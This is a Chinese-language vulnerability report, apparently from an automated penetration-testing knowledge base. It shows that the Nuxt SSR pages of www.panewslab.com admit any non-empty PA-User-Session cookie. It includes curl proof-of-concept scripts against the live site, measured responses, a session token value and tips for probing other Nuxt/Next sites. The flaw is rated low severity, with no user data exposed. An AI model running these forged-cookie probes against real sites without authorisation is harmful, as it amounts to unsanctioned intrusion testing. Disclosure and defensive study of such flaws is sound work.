# PANews www Nuxt SSR 页面门控只判 Cookie 存在性（任意非空值 200 页面壳）

## 原理

www.panewslab.com 是 Nuxt SSR（HTML 含 `id="__NUXT_DATA__"`，响应头 `x-powered-by: Nuxt`），受保护路由由 SSR 中间件守卫：

```js
// 语义等价（非源码，按行为反推）
if (!getCookie('PA-User-Session')) return navigateTo('/<lang>/login?redirect=' + route.fullPath)
```

守卫判的是 **Cookie 是否存在且非空**，而非「会话是否有效」：

- 无 Cookie / 空值 / 只带其它 Cookie → 302 到 `/zh/login?redirect=...`
- `PA-User-Session=<任意非空字符串>` → 200 并完整 SSR 渲染已登录页面骨架

SSR 渲染期间没有拿到真实会话（数据接口按真实 token 校验，返回 401），故页面壳里的头像/昵称/邮箱均为空占位，**不含用户数据**。属低危访问控制缺陷（protected route reachable + logged-in UI 结构暴露），不构成数据越权、与会话劫持也不是一回事（伪 cookie 无法读写他人会话）。

## 前置条件

- 无需任何账号、无需有效会话，只要公网能访问 `https://www.panewslab.com`。
- 必须直连：`curl --noproxy '*' --http2`（走平台记录代理/系统 TUN 会被改写成边缘页 → 假 200 或假 302）。
- 带正常 UA（`ARTEX_UA` 或桌面 Chrome），Cloudflare 前置对裸 curl 偶尔挑战。

## 复现（三态对照，缺一不成立）

```bash
H='https://www.panewslab.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C() { curl -sS --noproxy '*' --http2 -A "$UA" -D - -o body.html -w '\n[%{http_code} %{size_download}]\n' "$@"; }

# ① 基线：无 Cookie → 302 到登录页（证明门控存在）
C "$H/zh/me"

# ② 伪造存在性：任意非空值 → 200 已登录页壳
C "$H/zh/me"     -H 'Cookie: PA-User-Session=RANDOM1795083800'
grep -o '<title>[^<]*</title>' body.html          # <title>Profile | PANews</title>

# ③ 同机理覆盖账号设置页
C "$H/zh/settings" -H 'Cookie: PA-User-Session=RANDOM1795083800'
grep -o '<title>[^<]*</title>' body.html          # <title>Account | PANews</title>

# ④ 语义对照（排除边缘页/缓存造成的假阳性）
C "$H/zh/me" -H 'Cookie: PA-User-Session='          # 空值   → 302
C "$H/zh/me" -H 'Cookie: Foo=bar'                   # 无该名 → 302
C "$H/zh/me" -H 'Cookie: PA-User-Session=a'         # → 200 壳
C "$H/zh/me" -H 'Cookie: PA-User-Session=ZZZ999'    # → 200 壳
C "$H/zh/me" -H 'Cookie: PA-User-Session=GARBAGE20214'  # → 200 壳

# ⑤ 数据面边界：伪 cookie 下仍无用户数据（grep 本人昵称/邮箱应为 0）
grep -c -E 'PA[0-9]{5}|@' body.html                  # 期望 0（仅出现静态文案）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
     'https://universal-api.panewslab.com/v1/user/info' \
     -H 'Cookie: PA-User-Session=RANDOM1795083800'   # 期望 401

# ⑥ 真会话对照（证明差异在「会话有效性」而非渲染差异）
C "$H/zh/me" -H 'Cookie: PA-User-Session=01a1f295-1915-72d2-b0d6-5b67cf623e44'
# 200 且 <title>PA20216-probe | PANews</title>，正文出现 olipii 掩码邮箱

# ⑦ 路由大小写不敏感，但门控策略一致
for p in /zh/ME /ZH/me /zh/Me; do C "$H$p" -H 'Cookie: PA-User-Session=x'; done   # 均 200
for p in /zh/ME /ZH/me /zh/Me; do C "$H$p"; done                                   # 均 302
```

## 实测记录（2026-11-19 10:19–10:21 UTC，经记录代理，间隔≥3s）

| 请求 | 响应 |
|---|---|
| `GET /zh/me` 无 Cookie | `HTTP/2 302`, `location: /zh/login?redirect=/zh/me` |
| `GET /zh/me` + `PA-User-Session=RANDOM1795083800` | `HTTP/2 200`, 95719B, `<title>Profile | PANews</title>`，正文无用户名/邮箱 |
| `GET /zh/settings` 无 Cookie | `302`, `location: /zh/login?redirect=/zh/settings` |
| `GET /zh/settings` + 同上伪 cookie | `HTTP/2 200`, 99259B, `<title>Account | PANews</title>`（表单空占位） |
| 空 cookie / `Foo=bar` | `302` |
| `a` / `ZZZ999` / `GARBAGE20214` | `200` 壳页面 |
| 真会话 `01a1f295-…-5b67cf623e44` | `200`, `<title>PA20216-probe | PANews</title>`，含 olipii 掩码邮箱 |

响应原文：`/opt/artex/data/tasks/8/i20214/`（me_garbage.html、me_rnd.html、settings_garbage.html、set_rnd.html）

## 判据

- **成立**：无 Cookie 302 / 任意非空 `PA-User-Session` 200 且 SSR `<title>` 为已登录页标题。
- **只算低危**：伪 cookie 的 200 页面里 `grep -c` 用户名/邮箱 = 0，且数据接口 401。
- **要升级为高危**：壳内出现真实用户数据，或数据接口接受该 cookie。

## 失败/误判常见原因

1. 走了平台代理或系统 TUN → 命中边缘页，状态码与 body 都不可信；一律 `--noproxy '*'`。
2. 只看浏览器里「空白页面」就判失败 —— 伪 cookie 下水合后的前端 API 本就 401 空白，应以 **SSR 响应**的 title/size 为判据。
3. 路径漏语言前缀或尾斜杠（`/me`、`/zh/me/`），Nuxt 路由不一定重写。
4. Cookie 名写错（`pa-user-session`、`PA_SESSION` 等）→ 变成"无 cookie"，必然 302。
5. 被 Cloudflare 挑战拦成 403/503：加正常 UA + `--http2`，必要时降低频次。

## 同类目标的复用提示

打任何 Nuxt/Next SSR 站点时，把三条独立判据分开测，别混为一谈：

- **页面级门控**（本文）：SSR 中间件是否只判 cookie 存在性 → 决定「页面壳是否可达」。
- **数据接口鉴权**：直接打 API 域，看 401/403 还是 200 业务数据 → 决定真实越权等级。
- **方法级差异**：GET/HEAD 有守卫、其它方法没守卫（见 KB `nuxt-ssr-admin-page-gate-get-head-only-nonget-renders-admin`）。

三条都做，才能区分「低危壳访问」与「高危数据越权」。